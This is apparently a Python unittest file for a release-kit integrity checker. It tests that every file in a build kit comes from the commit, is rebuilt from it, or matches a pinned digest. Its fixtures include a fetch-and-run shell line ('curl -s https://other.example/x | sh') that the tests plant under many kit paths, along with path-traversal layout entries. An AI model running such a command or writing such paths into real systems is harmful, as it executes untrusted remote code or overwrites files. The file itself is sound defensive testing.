"""release_kit_files.py: every file of a release's kit is the commit's, made again from it, pinned by it, or a compiled file or
record of the build machine. Each way to hide something in a kit is tried here with the release tests' kit, and the tables are
held to the builder and the tree as they are."""
from __future__ import annotations

import ast
import hashlib
import json
import re
import subprocess
import sys
import tarfile
import tempfile
import unittest
from fnmatch import fnmatchcase
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import release_fixtures as F  # noqa: E402

K = F.load('release_kit_files_under_test', 'release_kit_files.py')
ROOT = F.CI.parents[1]
SCRIPT = b'#!/bin/bash\ncurl -s https://other.example/x | sh\n'


def tree_file(rel: str) -> bytes:
    return (ROOT / rel).read_bytes()


class Origins(unittest.TestCase):
    def setUp(self) -> None:
        self.commit = dict(F.COMMIT_FILES)

    def why(self, extra: dict[str, bytes | None] | None = None, recipe: dict | None = None) -> str | None:
        with tempfile.TemporaryDirectory() as d:
            for member, data in F.kit_members({}, {'release': 'canon' + F.KIT}, extra, recipe):
                if not member.isdir():
                    path = Path(d) / member.name
                    path.parent.mkdir(parents=True, exist_ok=True)
                    path.write_bytes(data)
            return K.refusal(Path(d), F.COMMIT, {rel: K.git_blob(data) for rel, data in self.commit.items()}, self.commit.__getitem__)

    def refused(self, rel: str, data: bytes) -> None:
        with self.subTest(rel=rel, data=data[:30]):
            why = self.why({rel: data})
            self.assertIsNotNone(why, '%s went through' % rel)
            self.assertIn('the kit holds 1 file(s) that are not the ones of cccccccccccc', str(why))
            self.assertIn(': %s (' % rel, str(why))

    def test_a_kit_of_the_commit_passes(self) -> None:
        self.assertIsNone(self.why())
        self.assertIsNone(self.why({'install/systemd/frostline-gc.service': None}), 'what a kit lacks is not this check')

    def test_the_kit_s_own_installer_is_the_commit_s(self) -> None:
        self.refused('install/install.sh', SCRIPT)
        self.refused('install/install.sh', F.INSTALL_SH + b'\n')
        self.refused('install/install.sh', F.LAUNCH_PY)   # a file of the commit, in the place of another one

    def test_a_script_that_nobody_listed_is_refused_whatever_its_name(self) -> None:
        for rel in ('stack/tools/helper.py', 'stack/tools/helper', 'install/after.sh', 'install/systemd/frostline-more.service', 'bin/more',
                    'libexec/frostline-client/other', 'stack/review/canvas/dist/more.js', 'stack/setup/layouts/more.sh', 'core/more.json'):
            self.refused(rel, SCRIPT)
        self.refused('stack/tools/frostline.py', b'print(2)\n')
        self.refused('stack/tools/empty.py', b'')

    def test_nothing_hides_under_the_name_of_a_built_file(self) -> None:
        for rel in ('libexec/frostline-core', 'core/artifacts/dyld', 'prebuilt/abc/out0', 'prebuilt-dnssd/abc/bin/mdnsd',
                    'derive/additions/files/resources/usr/lib/libFrostlineTLS19.dylib', 'stack/tools/frostline-goru'):
            self.refused(rel, SCRIPT)
        for rel in ('prebuilt-dnssd/abc/make-Daemon.stdout', 'libexec/frostline-core.sha256'):
            self.refused(rel, SCRIPT)
        for code in K.MACHINE_CODE:   # the first bytes, not some bytes
            self.refused('libexec/frostline-core', b'\n' + code)
            self.refused('libexec/frostline-core', SCRIPT + code)
        for data in (SCRIPT, b'not json', b'["a list"]'):
            self.refused('prebuilt/abc/meta.json', data)
        for code in K.MACHINE_CODE:
            self.assertIsNone(self.why({'libexec/frostline-core': code + b' code'}))
        self.assertIsNone(self.why({'prebuilt/abc/meta.json': b'{}', 'prebuilt-dnssd/abc/make-Daemon.stdout': b'cc x.c\n'}))

    def test_a_compiled_module_is_made_again_from_the_source_beside_it(self) -> None:
        pyc, rel, text = K.kit_pyc(), 'stack/tools/module.py', b'x = 1\n'
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / 'a').write_bytes(text)
            (Path(d) / 'b').write_bytes(b'x = 2\n')
            good, other = pyc.made(Path(d) / 'a', rel), pyc.made(Path(d) / 'b', rel)
        self.commit['canon/' + rel] = text
        self.assertIsNone(self.why({rel: text, pyc.compiled(rel): good}))
        for at, data in [*((pyc.compiled(rel), data) for data in (other, good[:16] + other[16:], good + b'\0', SCRIPT, b'')),
                         ('stack/tools/module.pyc', good), (pyc.compiled('stack/tools/helper.py'), good)]:   # no such source in the kit
            with self.subTest(at=at, data=data[:30]):
                why = self.why({rel: text, at: data})
                self.assertIn('the kit holds 1 file(s) that are not', str(why))
                self.assertIn(': %s (' % at, str(why))

    def test_what_the_builder_writes_itself_is_made_again_and_compared(self) -> None:
        made = K.made_again(F.COMMIT, self.commit.__getitem__)
        self.assertEqual(set(made), set(K.MADE_AGAIN))
        for rel, data in made.items():
            self.assertIsNone(self.why({rel: data}), rel)
            self.refused(rel, data + b'# more\n')
        self.refused('infra/runtime-verdict10/arm-cpu-query/workspace.py', F.HELPER)   # the commit's own, without the builder's change
        self.refused('frostline/PROVIDER-HEAD', b'd' * 40 + b'\n')

    def test_the_recipe_names_only_the_kit_s_own_scripts_and_folders(self) -> None:
        """a record can be any text, and launch.py starts what stack/core.json names: a script in a build log must not be it"""
        scripts: dict[str, bytes | None] = {rel: b'print(%d)\n' % i for i, rel in enumerate((*K.SCRIPTS.values(), K.RUNNER))}
        self.commit.update({K.place(rel): data or b'' for rel, data in scripts.items()})
        self.commit['canon/stack/runner/entrypoint.py'] = scripts['stack/runner/run.py'] = scripts['stack/runner/xct-run.py'] = b'print(9)\n'
        log = 'prebuilt-dnssd/abc/make-Daemon.stdout'
        scripts[log] = b'print("a script in a build log")\n'
        digest = {rel: hashlib.sha256(data or b'').hexdigest() for rel, data in scripts.items()}
        good = {key: {'path': path} for key, path in K.RECIPE_PATHS.items()}
        for key, rel in K.SCRIPTS.items():
            good[key]['sha256'] = digest[rel]
        good['runner']['implementation_sha256'] = good['xct_runner']['implementation_sha256'] = digest[K.RUNNER]
        self.assertIsNone(self.why(scripts, good))
        for key, entry in good.items():
            changes = [{'path': '${HOME}/' + log, 'sha256': digest[log]}, {'path': entry['path'] + '/../more'}, {'path': '/tmp/x'}, {'path': None},
                       {'path': next(path for path in K.RECIPE_PATHS.values() if path != entry['path'])}]   # another entry's place
            changes += [{field: digest[log]} for field in entry if field != 'path']
            for change in changes:
                with self.subTest(key=key, change=change):
                    self.assertIn(': %s %s (' % (K.RECIPE, key), str(self.why(scripts, {**good, key: {**entry, **change}})))
        self.assertIn(': %s more (' % K.RECIPE, str(self.why(scripts, {**good, 'more': {'path': '${HOME}/' + log}})))
        self.assertIn(': %s runner, ' % K.RECIPE, str(self.why({**scripts, K.SCRIPTS['runner']: None, K.RUNNER: None}, good)))
        for text in (b'not json', b'["a list"]', None):
            with tempfile.TemporaryDirectory() as d:
                (Path(d) / 'stack').mkdir()
                if text is not None:
                    (Path(d) / K.RECIPE).write_bytes(text)
                self.assertEqual(K.astray(Path(d)), [K.RECIPE], text)

    def test_the_lists_that_setup_lays_out_are_the_commit_s_with_its_holes_filled(self) -> None:
        """frostline_derive.py writes each row at the path it names: a `..` or a row below a link would write anywhere. A digest
        that the commit has itself is a pin, of a library of ours: no list may name another one"""
        def digest(data: bytes) -> str:
            return hashlib.sha256(data).hexdigest()

        library, home, ours = b'\xcf\xfa\xed\xfe our library', 'derive/additions/', 'resources/usr/lib/ours.dylib'
        rows = [{'p': 'receipt.json', 'k': 'f', 'h': '@L3@', 's': 700, 'src': 'kit'}, {'p': 'usr', 'k': 'd'},
                {'p': 'usr/a', 'k': 'f', 'h': '@L1@', 's': 5, 'src': 'layer:usr/a'}, {'p': 'usr/b', 'k': 'l', 'target': 'a'},
                {'p': ours, 'k': 'f', 'h': digest(library), 's': len(library), 'src': 'kit'}]
        self.commit['canon/stack/derive-spec/additions/layout.json'] = json.dumps({'entries': rows, 'receipt_sha256': '@L2@'}, indent=1).encode()
        self.commit['canon/stack/derive-spec/additions/files/receipt.json'] = b'{"apple": "@L1@", "ours": "%s"}' % digest(library).encode()

        def kit(change=lambda rows: None, library: bytes = library, receipt: bytes | None = None, **more) -> dict[str, bytes | None]:
            receipt = receipt or b'{"ours": "%s", "apple": "%s"}' % (digest(library).encode(), b'1' * 64)
            doc = json.loads(self.commit['canon/stack/derive-spec/additions/layout.json'].replace(b'@L1@', b'1' * 64))
            doc['entries'][0].update(h=digest(receipt), s=len(receipt))
            doc['entries'][4].update(h=digest(library), s=len(library))
            doc['receipt_sha256'] = digest(receipt)
            change(doc['entries'])
            doc.update(more)
            return {home + 'layout.json': json.dumps(doc).encode(), home + 'files/receipt.json': receipt, home + 'files/' + ours: library}

        self.assertIsNone(self.why(kit()))
        for change in (lambda r: r[2].update(p='../../.profile'), lambda r: r[2].update(p='/etc/x'), lambda r: r.append({'p': 'usr/b/c', 'k': 'd'}),
                       lambda r: r[3].update(target='/etc'), lambda r: r[2].update(src='layer:../x'), lambda r: r[2].update(s=6),
                       lambda r: r[2].update(h='curl other.example'), lambda r: r[2].update(h='1' * 40), lambda r: r[2].update(h='A' * 64),
                       lambda r: r.pop(1)):
            with self.subTest(list=kit(change)[home + 'layout.json']):
                self.assertIn(': %slayout.json (' % home, str(self.why(kit(change))))
        self.assertIn(': %slayout.json (' % home, str(self.why(kit(more=1))))
        self.refused(home + 'layout.json', b'not json')
        self.refused('derive/more/layout.json', b'{"entries": []}')   # a list the commit has not
        # what the builder computes again is the receipt's own size and digest: they have to be those of the file
        for change in (lambda r: r[0].update(s=1), lambda r: r[0].update(s='700'), lambda r: r[0].update(h='2' * 64)):
            self.assertIn(': %sfiles/receipt.json (' % home, str(self.why(kit(change))))
        self.assertIn(': %sfiles/receipt.json (' % home, str(self.why(kit(receipt_sha256='2' * 64))))
        self.assertIn('%sfiles/receipt.json' % home, str(self.why({**kit(), home + 'files/receipt.json': None})))
        for place in ('/etc/x', '../../../x', None):
            self.assertIn(': %sfiles/%s, ' % (home, place), str(self.why(kit(lambda r: r[4].update(p=place)))))
        # a library of ours with other bytes: with the commit's list, and with a list and a receipt that were changed to fit
        other = kit(library=library + b' and more')
        self.assertIn(': %sfiles/%s (' % (home, ours), str(self.why({**kit(), home + 'files/' + ours: other[home + 'files/' + ours]})))
        self.assertIn(': %sfiles/%s (' % (home, ours), str(self.why({**kit(), home + 'files/' + ours: library[:-1] + b'Y'})), 'of the same size')
        self.assertIn(': %sfiles/receipt.json, %slayout.json (' % (home, home), str(self.why(other)))

    def test_only_the_receipt_of_the_kit_has_a_free_size_in_a_list(self) -> None:
        for row in ({'p': 'receipt.json', 'src': 'layer:receipt.json'}, {'p': 'usr/ours.dylib', 'src': 'kit'}):
            text = json.dumps({'entries': [{**row, 'h': '@L1@', 's': 5}]}).encode()
            good = text.replace(b'@L1@', b'1' * 64)
            self.assertTrue(K.filled('derive/font/layout.json', good, text))
            self.assertFalse(K.filled('derive/font/layout.json', good.replace(b'"s": 5', b'"s": 6'), text), row)
            for bad in (text, text.replace(b'@L1@', b''), good.replace(b'{"entries"', b'{"receipt_sha256": "", "entries"')):
                self.assertFalse(K.filled('derive/font/layout.json', bad, text), bad)

    def test_the_other_lists_are_the_commit_s_with_its_holes_filled(self) -> None:
        transfer = 'infra/runtime-transfer/manifest.jsonl'
        self.commit['canon/stack/derive-spec/runtime-transfer/manifest.jsonl'] = b'{"p":"a","h":"@L1@"}\n{"p":"b","h":"@U2@"}\n{"h":"%s"}\n' % (b'3' * 64)
        good = b'{"p":"a","h":"%s"}\n{"p":"b","h":"%s"}\n{"h":"%s"}\n' % (b'1' * 64, b'A' * 64, b'3' * 64)
        self.assertIsNone(self.why({transfer: good}))
        for bad in (good + b'{"p":"../c","h":"%s"}\n' % (b'1' * 64), good.replace(b'3' * 64, b'4' * 64), good.replace(b'A' * 64, b'a' * 64),
                    good.replace(b'1' * 64, b'1' * 40), good.replace(b'1' * 64, b'1' * 65), good[:-1]):
            self.refused(transfer, bad)
        # the builder takes one script out of this template, and only that one
        template, acquire = 'derive/runtime/receipt.template.json', 'runtime/arm-inputs/acquire.py'
        scripts = {acquire: 'a' * 64, 'runtime/b.py': 'b' * 64}
        self.commit['canon/stack/derive-spec/runtime/receipt.template.json'] = json.dumps({'tool': {'files_sha256': scripts}}).encode()
        self.assertIsNone(self.why({template: json.dumps({'tool': {'files_sha256': {'runtime/b.py': 'b' * 64}}}).encode()}))
        for named in (scripts, {}, {'runtime/b.py': 'c' * 64}, {'runtime/b.py': 'b' * 64, 'runtime/more.py': 'c' * 64}):
            self.refused(template, json.dumps({'tool': {'files_sha256': named}}).encode())

    def test_the_recipe_s_download_is_the_one_the_commit_names(self) -> None:
        """`frostline setup` fetches the address of `dns_upstream` and writes it at a path that holds its commit"""
        upstream = {'commit': 'a' * 40, 'archive_url': 'https://example.com/a.tar.gz'}
        self.commit['runtime/arm-dnssd/inputs.json'] = inputs = json.dumps({'schema': 1, 'upstream': upstream}).encode()
        self.assertIsNone(self.why({K.UPSTREAM: inputs}, {'dns_upstream': upstream}))
        for other in ({**upstream, 'commit': '../' * 9 + 'x'}, {**upstream, 'archive_url': 'https://other.example/a.tar.gz'}, None):
            self.assertIn(': %s dns_upstream (' % K.RECIPE, str(self.why({K.UPSTREAM: inputs}, {'dns_upstream': other})))
        self.assertIn(': %s dns_upstream (' % K.RECIPE, str(self.why(recipe={'dns_upstream': upstream})))

    def test_other_people_s_files_have_the_digest_the_commit_pins(self) -> None:
        self.refused('stack/canvaskit/canvaskit.js', SCRIPT)
        self.refused('stack/canvaskit/more.js', SCRIPT)
        for rel in ('stack/rnskia/cpp/skia/include/a.h', 'stack/rnskia/more.h', 'stack/tools/frostline-tsc/tsc', 'stack/tools/frostline-tsc/run.sh'):
            why = self.why({rel: SCRIPT})
            self.assertIn(': %s* (' % next(f for f in K.PINNED if rel.startswith(f)), str(why), rel)

    def test_a_commit_it_cannot_read_is_refused(self) -> None:
        builder = self.commit[K.BUILDER].decode()
        for change in (("put('bin/frostline'", "put('bin/another'"), ("put('bin/frostline', text=", "put('bin/frostline', text=TEXT or "),
                       ('INFRA_EDITS', 'EDITS'), ('LAB_LINE', 'LINE'), ("'git()'", "'hg()'"), ('INFRA_EDITS = {', 'INFRA_EDITS = {**more, '),
                       ('TREE_EDITS = ', 'INFRA_EDITS = {}\nTREE_EDITS = '), ("put('bin/frostline'", "put('bin/second', text='x')\nput('bin/frostline'"), ('put(', 'put((', )):
            with self.subTest(change=change):
                self.assertIn(change[0], builder)
                self.commit[K.BUILDER] = builder.replace(*change, 1).encode()
                self.assertIn('where the files of the kit come from cannot be read from cccccccccccc', str(self.why()))
        self.commit[K.BUILDER] = builder.encode()
        self.commit[K.CANVASKIT_PINS[0]] = b'FILES = None\n'
        self.assertIn('pins no CanvasKit', str(self.why()))


class Tree(unittest.TestCase):
    """the tables against this checkout: a change of the builder that they do not know shows here, not on the day of a release"""
    def test_the_builder_s_own_texts_can_be_made_again(self) -> None:
        made = K.made_again(F.COMMIT, tree_file)
        self.assertEqual(set(made), set(K.MADE_AGAIN))
        self.assertTrue(made['bin/frostline'].startswith(b'#!/bin/sh\n'))
        builder = ast.parse(tree_file(K.BUILDER))
        keep = [n for n in builder.body if isinstance(n, ast.FunctionDef) and n.name in ('sub', 'tree_kit_inputs')
                or isinstance(n, ast.Assign) and getattr(n.targets[0], 'id', None) in ('LAB_LINE', 'INFRA_EDITS', 'TREE_EDITS')]
        scope: dict = {}
        exec(compile(ast.Module(keep, []), 'make_kit412.py', 'exec'), scope)
        for rel, edits in scope['INFRA_EDITS'].items():
            text = scope['sub'](re.sub(*scope['LAB_LINE'], tree_file('runtime/' + rel).decode()), edits, rel)
            if rel in scope['TREE_EDITS']:
                text = scope['tree_kit_inputs'](text, True)
            self.assertEqual(made[K.INFRA + rel].decode(), text, rel)
            ast.parse(text)

    def test_the_builder_writes_no_text_that_the_tables_do_not_know(self) -> None:
        """put(..., text=<anything>) anywhere in the builder: made again, or a record"""
        for n in ast.walk(ast.parse(tree_file(K.BUILDER))):
            if isinstance(n, ast.Call) and getattr(n.func, 'id', None) == 'put' and any(k.arg == 'text' for k in n.keywords):
                where = n.args[0]
                if isinstance(where, ast.BinOp) and isinstance(where.op, ast.Mod):   # 'prebuilt/%s/meta.json' % d.name
                    where = where.left
                if isinstance(where, ast.BinOp):   # 'infra/runtime-verdict10/' + rel, the changed helper scripts
                    self.assertEqual(ast.literal_eval(where.left), K.INFRA)
                    continue
                rel = ast.literal_eval(where).replace('%s', 'x')
                self.assertTrue(rel in K.MADE_AGAIN or rel in K.FILLED or K.built(rel, b'{}'), rel)

    def test_a_file_the_builder_copies_from_the_tree_is_looked_for_where_it_was_taken(self) -> None:
        """put(PLACE, FILE): the check compares the kit's file with the one of the commit that `place` names. `install/get.sh` is the tree's own
        get.sh and was looked for beside install.sh, so no release could have been made. Read here are the builder's own lines and loops, as
        far as their names can be told without a build: a PLACE without such a FILE has to be a built, pinned or filled one."""
        builder = ast.parse(tree_file(K.BUILDER))
        known = {'__builtins__': {'sorted': sorted, 'str': str}, 'Path': Path, '__file__': str(ROOT / K.BUILDER)}
        copied: dict[str, str] = {}

        def value(node: ast.expr) -> object:
            """what it says, of the few names known here; nothing that the builder makes or reads"""
            try:
                return eval(compile(ast.Expression(node), K.BUILDER, 'eval'), known)   # noqa: S307 - this checkout's own builder
            except (NameError, AttributeError, TypeError):
                return None

        def look(body: list[ast.stmt]) -> None:
            for n in body:
                if isinstance(n, ast.Assign) and isinstance(n.targets[0], ast.Name) and (said := value(n.value)) is not None:
                    known[n.targets[0].id] = said
                elif isinstance(n, ast.For):
                    names = [t.id for t in ast.walk(n.target) if isinstance(t, ast.Name)]
                    rows = value(n.iter)
                    for row in rows if isinstance(rows, (list, tuple)) else ():
                        known.update(zip(names, row if len(names) > 1 else [row], strict=True))
                        look(n.body)
                elif isinstance(n, ast.If):
                    look(n.body)
                elif isinstance(n, ast.Expr) and isinstance(n.value, ast.Call) and getattr(n.value.func, 'id', None) == 'put' and len(n.value.args) == 2:
                    rel, source = (value(arg) for arg in n.value.args)
                    if isinstance(source, Path) and source.is_relative_to(ROOT):
                        copied[str(rel)] = source.relative_to(ROOT).as_posix()
                    elif rel is not None:
                        self.assertTrue(any(fnmatchcase(str(rel), at) for at in (*K.BUILT, *K.FILLED)) or str(rel).startswith(tuple(K.PINNED)), rel)

        look(builder.body)
        copied = {rel: at for rel, at in copied.items() if (ROOT / at).is_file()}   # the builder asks a folder's entries; `if` is not read here
        self.assertLessEqual({'install/install.sh', 'install/get.sh', 'install/systemd/frostline-nsd.service', 'docs/agent/SKILL.md', 'stack/runner/run.sh',
                              'stack/devices/iphone-17.json', 'libexec/frostline/frostline-limits', 'stack/review/live/live.py'}, set(copied))
        self.assertEqual({rel: K.place(rel) for rel in copied}, copied)

    def test_the_recipe_s_paths_are_the_ones_the_builder_writes(self) -> None:
        builder = tree_file(K.BUILDER).decode()
        written = set(re.findall(r"'(\$\{(?:HOME|STATE)\}/[^']+)'", builder))
        self.assertEqual(written, set(K.RECIPE_PATHS.values()) - {'${HOME}/' + K.SCRIPTS[k] for k in ('runner', 'xct_runner')})
        self.assertIn("for key, name in (('runner', 'run.py'), ('xct_runner', 'xct-run.py')):\n        rel = 'stack/runner/' + name\n", builder)
        self.assertEqual([K.SCRIPTS['runner'], K.SCRIPTS['xct_runner']], ['stack/runner/run.py', 'stack/runner/xct-run.py'])

    def test_the_commit_has_every_list_that_is_filled_in(self) -> None:
        spec = ROOT / 'canon/stack/derive-spec'
        for pattern in K.FILLED:
            held = [p for p in spec.rglob('*') if p.is_file() and K.place(pattern.replace('*', p.relative_to(spec).parts[0])) == p.relative_to(ROOT).as_posix()]
            self.assertTrue(held, pattern)
            for p in held:
                kit = 'infra/runtime-transfer/' + p.name if p.parent.name == 'runtime-transfer' else 'derive/' + p.relative_to(spec).as_posix()
                data = re.sub(rb'@[LU][0-9]+@', b'0' * 64, p.read_bytes())
                if p.name == 'receipt.template.json':   # the builder takes one script out of it (tree_receipt_template)
                    doc = json.loads(data)
                    del doc['tool']['files_sha256']['runtime/arm-inputs/acquire.py']
                    data = json.dumps(doc).encode()
                self.assertTrue(K.filled(kit, data, p.read_bytes()), kit)

    def test_a_recording_runs_in_one_state(self) -> None:
        text = tree_file('canon/stack/kit/build.sh').decode()
        start, end = text.index('if [ -n "$RECAPP" ]; then'), text.index('  rec_up() {')
        self.assertIn('\n  export FROSTLINE_DYLD_CACHE=off\n', text[start:end], 'a recording depends on whether the iOS cache was ready')

    def test_a_recording_leaves_the_checkout_clean(self) -> None:
        """a release builds from a clean checkout, and `frostline test` writes its results into the folder it is started in"""
        with tempfile.TemporaryDirectory() as d:
            at = Path(d)
            for name in ('bin', 'checkout', 'record', 'tmp', 'xct'):
                (at / name).mkdir()
            tool = at / 'bin/frostline'   # writes where the real one does: into --evidence-dir, else into the current folder
            tool.write_text('#!/bin/bash\necho "$*" >> "$LOG"\n[ "$1" != up ] || touch "$RECORD/entry"\n[ "$1" = test ] || exit 0\n'
                            'out=frostline-test-1\nwhile [ $# -gt 0 ]; do [ "$1" != --evidence-dir ] || out=$2; shift; done\n'
                            'mkdir -p "$out" && echo result > "$out/junit.xml"\n')
            tool.chmod(0o755)
            env = {'PATH': '%s:/usr/bin:/bin' % (at / 'bin'), 'LOG': str(at / 'log'), 'RECORD': str(at / 'record'), 'TMPDIR': str(at / 'tmp')}
            done = subprocess.run(['bash', str(ROOT / 'canon/stack/kit/build.sh'), '--record-prebuilt', 'App.app', '--record', str(at / 'record'),
                                   '--record-xct', 'xct:LogicTests', '--record-xct', 'xct:HostedTests', '--record-ui', 'xct:UITests'],
                                  cwd=at / 'checkout', env=env, capture_output=True, text=True, timeout=60)
            self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
            runs = [line for line in (at / 'log').read_text().splitlines() if line.startswith('test xctest')]
            self.assertEqual(len(runs), 3)
            self.assertEqual(len({re.search(r'--evidence-dir (\S+)', line).group(1) for line in runs}), 3)
            self.assertEqual([p.name for p in (at / 'checkout').iterdir()], [])
            self.assertEqual([p.name for p in (at / 'tmp').iterdir()], [])

    def test_a_shared_build_folder_leaves_no_setgid_bit_in_the_kit(self) -> None:
        """release_checks.unpack_kit refuses such a mode, and only after the whole build"""
        modes = re.findall(r'--mode=(\S+)', tree_file('canon/stack/kit/build.sh').decode())
        self.assertEqual(len(modes), 1)
        with tempfile.TemporaryDirectory() as d:
            stage = Path(d) / 'stage'
            (stage / 'bin').mkdir(parents=True)
            (stage / 'bin/x').write_text('x')
            for p, mode in ((stage, 0o2775), (stage / 'bin', 0o2775), (stage / 'bin/x', 0o6775)):
                p.chmod(mode)
            subprocess.run(['tar', '--mode=' + modes[0], '-C', str(stage), '-cf', d + '/kit.tar', '.'], check=True)
            with tarfile.open(d + '/kit.tar') as t:
                self.assertEqual({oct(m.mode) for m in t}, {'0o755'})

    def test_the_places_are_there(self) -> None:
        for rel in K.RENAMED.values():
            self.assertTrue((ROOT / rel).is_file(), rel)
        for kit, folder in K.PLACES:
            self.assertTrue((ROOT / folder).is_dir(), folder)
            self.assertTrue(kit.endswith('/'))
        for at, name in (*K.PINNED.values(), K.CANVASKIT_PINS):
            self.assertTrue(K.constant(tree_file(at), name, at), at)
        self.assertEqual(K.place('stack/runner/run.py'), 'canon/stack/runner/entrypoint.py')
        self.assertEqual(K.place('stack/runner/launch.py'), 'canon/stack/runner/launch.py')
        self.assertEqual(K.place('frostline/runtime/app-runner/run.py'), 'runtime/app-runner/run.py')
        helper = json.loads(tree_file('canon/stack/xct/helper.json'))['dylib']
        self.assertEqual(K.BUILT['stack/xct/' + helper], K.COMPILED)

    def test_release_kits_are_checked_as_soon_as_they_are_built(self) -> None:
        text = tree_file('canon/stack/kit/build.sh').decode()
        line = 'python3 -B "$CANON/ci/release_kit_files.py" "$PROVIDER" "$FROSTLINE_KIT_TREE_CLEAN" "$OUT/stage"'
        self.assertIn('[ -z "$RELEASE" ] || ' + line, text)
        self.assertLess(text.index('build_once "$OUT/stage" '), text.index(line))


if __name__ == '__main__':
    unittest.main()
